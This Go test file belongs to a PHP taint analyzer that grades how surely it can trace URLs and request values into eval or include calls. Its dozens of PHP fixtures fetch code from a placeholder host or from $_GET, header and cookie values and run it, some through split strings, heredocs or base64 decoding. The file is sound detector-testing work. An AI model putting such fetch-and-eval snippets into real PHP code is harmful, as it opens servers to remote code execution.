package phptaint

import (
	"context"
	"strings"
	"testing"
)

const testURL = "http://example.invalid/x"

type fetchPathCase struct {
	name, src string
	basis     Basis
}

func requireFetchPath(t *testing.T, conf Confidence, cases []fetchPathCase) {
	t.Helper()
	for _, test := range cases {
		t.Run(test.name, func(t *testing.T) {
			src := "<?php " + strings.ReplaceAll(test.src, "URL", testURL)
			got := analyzedFlow(t, src)
			if got.Confidence != conf || got.Basis != test.basis || got.ResolutionOffset != -1 {
				t.Errorf("confidence=%v basis=%s offset=%d, want %v %s -1\n%s",
					got.Confidence, got.Basis, got.ResolutionOffset, conf, test.basis, src)
			}
		})
	}
}

func TestFetchPathResolvesToHigh(t *testing.T) {
	requireFetchPath(t, ConfidenceHigh, []fetchPathCase{
		// Variables.
		{"variable", "$u = 'URL'; eval(file_get_contents($u));", BasisLiteral},
		{"fopen", "$u = 'URL'; eval(stream_get_contents(fopen($u, 'r')));", BasisLiteral},
		{"named argument", "$u = 'URL'; eval(file_get_contents(filename: $u));", BasisLiteral},
		{"copy chain", "$a = 'URL'; $b = $a; $c = $b; eval(file_get_contents($c));", BasisLiteral},
		{"copy cycle", "$a = $b; $b = $a; $b = 'URL'; eval(file_get_contents($a));", BasisLiteral},
		{"one of several values", "$u = '/etc/x'; if ($c) { $u = 'URL'; } eval(file_get_contents($u));", BasisLiteral},
		{"nested assignment", "eval(file_get_contents($u = 'URL'));", BasisLiteral},
		{"nested assignment on the right", "$a = $b = 'URL'; eval(file_get_contents($a));", BasisLiteral},
		{"null coalescing assignment", "$u ??= 'URL'; eval(file_get_contents($u));", BasisLiteral},
		{"null coalescing assignment in place", "eval(file_get_contents($this->u ??= 'URL'));", BasisLiteral},
		{"static variable", "function f() { static $u = 'URL'; eval(file_get_contents($u)); }", BasisLiteral},
		{"reference", "$r = &$u; $r = 'URL'; eval(file_get_contents($u));", BasisLiteral},
		{"reference from the source side", "$r = &$u; $u = 'URL'; eval(file_get_contents($r));", BasisLiteral},
		{"appended to a variable never set", "$a .= 'tp://e'; eval(file_get_contents('ht' . $a));", BasisLiteral},
		{"appended in pieces to a variable never set", "if ($c) { $a .= 'tp:'; $a .= '//e'; } eval(file_get_contents('ht' . $a));", BasisLiteral},
		{"in a function", "function f() { $u = 'URL'; eval(file_get_contents($u)); }", BasisLiteral},
		{"in a method", "class C { function f() { $u = 'URL'; eval(file_get_contents($u)); } }", BasisLiteral},
		{"in a closure", "$f = function () { $u = 'URL'; eval(file_get_contents($u)); };", BasisLiteral},
		{"in an arrow function", "$f = fn() => eval(file_get_contents(($u = 'URL') ? $u : ''));", BasisLiteral},
		{"imported function", "namespace A; use function file_get_contents as g; $u = 'URL'; eval(g($u));", BasisLiteral},
		{"error suppression and parentheses", "$u = ('URL'); eval(@file_get_contents(@($u)));", BasisLiteral},

		// Choices.
		{"ternary", "$u = $c ? '/x' : 'URL'; eval(file_get_contents($u));", BasisLiteral},
		{"short ternary", "eval(file_get_contents($c ?: 'URL'));", BasisLiteral},
		{"short ternary left value", "$c = 'URL'; eval(file_get_contents($c ?: '/x'));", BasisLiteral},
		{"null coalescing", "eval(file_get_contents($c['u'] ?? 'URL'));", BasisLiteral},
		{"match", "eval(file_get_contents(match ($c) { 1 => '/x', default => 'URL' }));", BasisLiteral},

		// Text building.
		{"split scheme across variables", "$a = 'ht'; $b = 'tp://example.invalid'; eval(file_get_contents($a . $b));", BasisLiteral},
		{"repeated appends", "$u = 'h'; $u .= 'tt'; $u .= 'p:'; $u .= '//example.invalid'; eval(file_get_contents($u));", BasisLiteral},
		{"append after a branch", "$u = $c ? 'ftp' : 'x'; $u .= '://example.invalid'; eval(file_get_contents($u));", BasisLiteral},
		{"append as a value", "$u = 'http:'; eval(file_get_contents($u .= '//example.invalid'));", BasisLiteral},
		{"interpolation", `$h = 'example.invalid'; $u = "http://$h/x"; eval(file_get_contents($u));`, BasisLiteral},
		{"interpolated scheme", `$s = 'https'; eval(file_get_contents("$s://example.invalid"));`, BasisLiteral},
		{"interpolated braces", `$s = ['p' => 'https']; eval(file_get_contents("{$s['p']}://example.invalid"));`, BasisLiteral},
		{"interpolated element", `$s = ['p' => 'https']; eval(file_get_contents("$s[p]://example.invalid"));`, BasisLiteral},
		{"interpolated dollar brace", `$s = 'https'; eval(file_get_contents("${s}://example.invalid"));`, BasisLiteral},
		{"interpolated dollar brace element", `$s = ['p' => 'https']; eval(file_get_contents("${s['p']}://example.invalid"));`, BasisLiteral},
		{"text next to an escape", `$u = "http://example.invalid/\x41"; eval(file_get_contents($u));`, BasisLiteral},
		{"heredoc", "$u = <<<X\nURL\nX; eval(file_get_contents($u));", BasisLiteral},
		{"nowdoc", "$u = <<<'X'\nURL\nX; eval(file_get_contents($u));", BasisLiteral},
		{"heredoc joined to text", "$u = <<<X\n  ht\n  X . 'tp://example.invalid'; eval(file_get_contents($u));", BasisLiteral},
		{"text joined to an indented heredoc", "$u = 'ht' . <<<X\n  tp://example.invalid\n  X; eval(file_get_contents($u));", BasisLiteral},
		{"path transform", "$u = 'URL'; eval(file_get_contents(dirname($u) . '/y'));", BasisLiteral},
		{"named path transform", "$u = 'URL'; eval(file_get_contents(dirname(levels: 1, path: $u)));", BasisLiteral},
		{"wrapped remote resource", "$u = 'URL'; eval(file_get_contents('php://filter/resource=' . $u));", BasisLiteral},

		// Arrays.
		{"array element", "$a = ['u' => 'URL']; eval(file_get_contents($a['u']));", BasisLiteral},
		{"array element, dynamic key", "$a = ['x' => '/x', 'u' => 'URL']; eval(file_get_contents($a[$k]));", BasisLiteral},
		{"list position", "$a = ['/x', 'URL']; eval(file_get_contents($a[1]));", BasisLiteral},
		{"list position after a named key", "$a = ['k' => 1, 'URL']; eval(file_get_contents($a[0]));", BasisLiteral},
		{"list position after a number key", "$a = [5 => '/x', 'URL']; eval(file_get_contents($a[6]));", BasisLiteral},
		{"number and text keys are one key", "$a = ['1' => 'URL']; eval(file_get_contents($a[1]));", BasisLiteral},
		{"append to an array", "$a[] = 'URL'; eval(file_get_contents($a[0]));", BasisLiteral},
		{"indexed write", "$a = []; $a['u'] = 'URL'; eval(file_get_contents($a['u']));", BasisLiteral},
		{"indexed write, dynamic key", "$a = []; $a[$k] = 'URL'; eval(file_get_contents($a['u']));", BasisLiteral},
		{"indexed text append", "$a['u'] = 'ht'; $a['u'] .= 'tp://example.invalid'; eval(file_get_contents($a['u']));", BasisLiteral},
		{"nested array", "$a = ['s' => ['u' => 'URL']]; eval(file_get_contents($a['s']['u']));", BasisLiteral},
		{"nested indexed write", "$a['s']['u'] = 'URL'; eval(file_get_contents($a['s']['u']));", BasisLiteral},
		{"array through a copy", "$a = ['u' => 'URL']; $b = $a; $b['v'] = 1; eval(file_get_contents($b['u']));", BasisLiteral},
		{"array through a branch", "$a = $c ? ['u' => '/x'] : ['u' => 'URL']; eval(file_get_contents($a['u']));", BasisLiteral},
		{"array spread", "$a = ['URL']; $b = [...$a]; eval(file_get_contents($b[0]));", BasisLiteral},
		{"list position after a spread", "$b = [...$a, 'URL']; eval(file_get_contents($b[3]));", BasisLiteral},
		{"list position after an unknown key", "$b = [$k => 1, 'URL']; eval(file_get_contents($b[3]));", BasisLiteral},
		{"element of a literal", "eval(file_get_contents(['URL'][0]));", BasisLiteral},
		{"foreach", "foreach (['/x', 'URL'] as $u) { eval(file_get_contents($u)); }", BasisLiteral},
		{"foreach over nested arrays", "foreach ([['u' => 'URL']] as $r) { eval(file_get_contents($r['u'])); }", BasisLiteral},
		{"foreach by reference", "$a = ['/x']; foreach ($a as &$v) { $v = 'URL'; } eval(file_get_contents($a[0]));", BasisLiteral},
		{"list destructuring", "[$x, $u] = ['/x', 'URL']; eval(file_get_contents($u));", BasisLiteral},
		{"keyed destructuring", "['u' => $u] = ['u' => 'URL']; eval(file_get_contents($u));", BasisLiteral},
		{"nested destructuring", "list(, list($u)) = ['/x', ['URL']]; eval(file_get_contents($u));", BasisLiteral},
		{"destructuring in foreach", "foreach ([[1, 'URL']] as [$x, $u]) { eval(file_get_contents($u)); }", BasisLiteral},
		{"reference to an element", "$r = &$a['u']; $r = 'URL'; eval(file_get_contents($a['u']));", BasisLiteral},
		{"array that holds itself", "$a = ['URL']; $a = [$a, $a[0]]; eval(file_get_contents($a[1]));", BasisLiteral},

		// Request values.
		{"request value", "eval(file_get_contents($_GET['u']));", BasisRequest},
		{"request value, dynamic key", "eval(file_get_contents($_POST[$k]));", BasisRequest},
		{"request value through a variable", "$u = $_REQUEST['u']; eval(file_get_contents($u));", BasisRequest},
		{"request array through a variable", "$g = $_COOKIE; eval(file_get_contents($g['u']));", BasisRequest},
		{"nested request value", "eval(file_get_contents($_GET['a']['u']));", BasisRequest},
		{"request value in foreach", "foreach ($_POST as $u) { eval(file_get_contents($u)); }", BasisRequest},
		{"request value with a suffix", "eval(file_get_contents($_GET['u'] . '/x.txt'));", BasisRequest},
		{"request value after an empty prefix", "$p = ''; eval(file_get_contents($p . $_GET['u']));", BasisRequest},
		{"interpolated request value", `eval(file_get_contents("$_GET[u]/x"));`, BasisRequest},
		{"request value or a local default", "eval(file_get_contents($_GET['u'] ?? '/x'));", BasisRequest},
		{"request header list", "$h = getallheaders(); eval(file_get_contents($h['X-U']));", BasisRequest},
		{"request header list, Apache", "eval(file_get_contents(apache_request_headers()['X-U']));", BasisRequest},
		{"header", "eval(file_get_contents($_SERVER['HTTP_X_U']));", BasisRequest},
		{"interpolated header", `eval(file_get_contents("$_SERVER[HTTP_X_U]"));`, BasisRequest},
		{"query string", "eval(file_get_contents($_SERVER['QUERY_STRING']));", BasisRequest},
		{"user name", "eval(file_get_contents($_SERVER['PHP_AUTH_USER']));", BasisRequest},
		{"request body as a path", "eval(file_get_contents(file_get_contents('php://input')));", BasisLiteral},
		{"request value through a path transform", "eval(file_get_contents(dirname($_GET['u'])));", BasisRequest},
		{"literal evidence wins over a request value", "$u = $_GET['u']; $u = 'URL'; eval(file_get_contents($u));", BasisLiteral},
	})
}

func TestFetchPathStaysLow(t *testing.T) {
	low := func(name, src string) fetchPathCase { return fetchPathCase{name, src, BasisUnresolved} }
	requireFetchPath(t, ConfidenceLow, []fetchPathCase{
		low("undefined variable", "eval(file_get_contents($u));"),
		low("parameter", "function f($u) { eval(file_get_contents($u)); }"),
		low("unknown text inside the scheme", "$a = 'http'; eval(file_get_contents($a . $x . '://example.invalid'));"),
		low("fragments in the wrong order", "$a = 'tp://'; $b = 'ht'; eval(file_get_contents($a . $b));"),
		low("other element by name", "$c = ['url' => 'URL', 'tpl' => '/x']; eval(file_get_contents($c['tpl']));"),
		low("other element by position", "$c = ['URL', '/x']; eval(file_get_contents($c[1]));"),
		low("other element after indexed writes", "$c['url'] = 'URL'; $c['tpl'] = '/x'; eval(file_get_contents($c['tpl']));"),
		low("whole array as a path", "$c = ['URL']; eval(file_get_contents($c));"),
		low("write to a copy of an array", "$a = ['u' => '/x']; $b = $a; $b['u'] = 'URL'; eval(file_get_contents($a['u']));"),
		low("same name in another function", "function g() { $u = 'URL'; } function f() { eval(file_get_contents($u)); }"),
		low("same name outside the function", "$u = 'URL'; function f() { eval(file_get_contents($u)); }"),
		low("same name inside a function", "function f() { $u = 'URL'; } eval(file_get_contents($u));"),
		low("closure capture", "$u = 'URL'; $f = function () use ($u) { eval(file_get_contents($u)); };"),
		low("property", "class C { function f() { $this->u = 'URL'; eval(file_get_contents($this->u)); } }"),
		low("static property", "class C { static $u = 'URL'; function f() { eval(file_get_contents(self::$u)); } }"),
		low("variable variable", "$u = 'URL'; $n = 'u'; eval(file_get_contents($$n));"),
		low("spread argument", "$a = ['URL']; eval(file_get_contents(...$a));"),
		low("other function", "$u = 'URL'; eval(file_get_contents(md5($u)));"),
		low("cast", "eval(file_get_contents((int) $_GET['u']));"),
		low("same-file function hides a builtin", "namespace A; function dirname($x) { return '/x'; } $u = 'URL'; eval(file_get_contents(dirname($u)));"),

		low("request value behind a directory constant", "eval(file_get_contents(__DIR__ . '/' . $_GET['f']));"),
		low("request value behind a fixed directory", "eval(file_get_contents('pages/' . $_GET['f']));"),
		low("request value behind an unknown prefix", "eval(file_get_contents($base . $_GET['f']));"),
		low("interpolated behind a fixed directory", `eval(file_get_contents("pages/$_GET[f]"));`),
		low("whole request array", "eval(file_get_contents($_GET));"),
		low("whole header list", "eval(file_get_contents(getallheaders()));"),
		low("request key in foreach", "foreach ($_GET as $k => $v) { eval(file_get_contents($k)); }"),
		low("request value in a function", "eval(file_get_contents(strtolower($_GET['u'])));"),
		low("uploaded file", "eval(file_get_contents($_FILES['f']['tmp_name']));"),
		low("server document root", "eval(file_get_contents($_SERVER['DOCUMENT_ROOT']));"),
		low("server script path", "eval(file_get_contents($_SERVER['PHP_SELF']));"),
		low("server path info", "eval(file_get_contents($_SERVER['PATH_INFO']));"),
		low("server key in the wrong case", "eval(file_get_contents($_SERVER['http_x_u']));"),
		low("server key unknown", "eval(file_get_contents($_SERVER[$k]));"),
		low("other stream contents as a path", "eval(file_get_contents(file_get_contents('php://stdin')));"),
	})
}

// Parts 2 to 4 only raise grades: a path held in a variable can name a file
// this very script downloaded, so knowing it is local proves nothing.
func TestResolutionNeverRemovesASource(t *testing.T) {
	requireFetchPath(t, ConfidenceLow, []fetchPathCase{
		{"local text", "$f = '/tmp/x'; eval(file_get_contents($f));", BasisUnresolved},
		{"directory constant", "$f = __DIR__ . '/x'; eval(file_get_contents($f));", BasisUnresolved},
		{"save, then read back", "$f = '/tmp/x'; copy('URL', $f); eval(file_get_contents($f));", BasisUnresolved},
	})
	for _, src := range []string{
		"<?php eval(file_get_contents('/etc/x'));",
		"<?php eval(file_get_contents(__DIR__ . '/x'));",
	} {
		if report := Analyze(context.Background(), []byte(src)); report.Status != StatusAnalyzed || len(report.Results) != 0 {
			t.Errorf("%s: %+v, want analyzed without a flow", src, report)
		}
	}
}

func TestSplitStatementDroppers(t *testing.T) {
	requireFetchPath(t, ConfidenceHigh, []fetchPathCase{
		{"fetch then eval", "$u = 'URL'; $c = file_get_contents($u); eval($c);", BasisLiteral},
		{"stream", "$u = 'URL'; $h = fopen($u, 'r'); eval(stream_get_contents($h));", BasisLiteral},
		{"write then include", "$u = 'URL'; $f = '/tmp/x'; file_put_contents($f, file_get_contents($u)); include $f;", BasisLiteral},
		{"helper with its own address", "function g() { $u = 'URL'; return file_get_contents($u); } eval(g());", BasisLiteral},
	})
	got := analyzedFlow(t, "<?php $u = '"+testURL+"'; $c = file_get_contents($u); eval(base64_decode($c));")
	if got.Confidence != ConfidenceCertain || got.Basis != BasisLiteral {
		t.Errorf("decoded content: confidence=%v basis=%s, want certain literal", got.Confidence, got.Basis)
	}
}

func TestResolutionIsOrderIndependent(t *testing.T) {
	statements := []string{
		"$a['p'] = $s;", "$s = 'ht';", "$s .= 'tp:';", "$u = $a['p'] . '//example.invalid';", "eval(file_get_contents($u));",
	}
	var permute func(k int)
	permute = func(k int) {
		if k == len(statements) {
			src := "<?php " + strings.Join(statements, " ")
			if got := analyzedFlow(t, src); got.Confidence != ConfidenceHigh || got.Basis != BasisLiteral {
				t.Errorf("%s: confidence=%v basis=%s", src, got.Confidence, got.Basis)
			}
			return
		}
		for i := k; i < len(statements); i++ {
			statements[k], statements[i] = statements[i], statements[k]
			permute(k + 1)
			statements[k], statements[i] = statements[i], statements[k]
		}
	}
	permute(0)
}

// A file whose fetch arguments are all plain text must not pay for the
// definition pass.
func TestLiteralFetchesSkipResolution(t *testing.T) {
	root, status, reason := parseSource([]byte("<?php $x = 1; eval(file_get_contents('/x')); eval(file_get_contents(('http://example.invalid'))); eval(curl_exec($c));"))
	if status != StatusAnalyzed {
		t.Fatal(reason)
	}
	all := collectScope(root)
	if got := undecidedFetches(all); len(got) != 0 {
		t.Errorf("%d fetches were sent to resolution, want none", len(got))
	}
}

// The fallback solver is the reference for the compiled one, so both must see
// the resolved grades.
func TestBothSolversUseResolvedFetches(t *testing.T) {
	root, status, reason := parseSource([]byte("<?php $u = '" + testURL + "'; $c = file_get_contents($u); $d = $c; eval($d);"))
	if status != StatusAnalyzed {
		t.Fatal(reason)
	}
	all := collectScope(root)
	paths := filePaths{root: root, tree: all.declarationTree(), calls: newResolvedCallIndex(all)}
	resolved, err := paths.resolveFetches(context.Background(), all)
	if err != nil {
		t.Fatal(err)
	}
	all.fetches = resolved.returned
	compiled, fallback := taintedLocals(all, summaryTables{}), taintedLocalsFallback(all, summaryTables{})
	for _, name := range []string{"c", "d"} {
		if got := compiled[name].strongest(); got != directGrade(ConfidenceHigh, BasisLiteral) || compiled[name] != fallback[name] {
			t.Errorf("$%s: compiled %+v, fallback %+v", name, got, fallback[name].strongest())
		}
	}
}
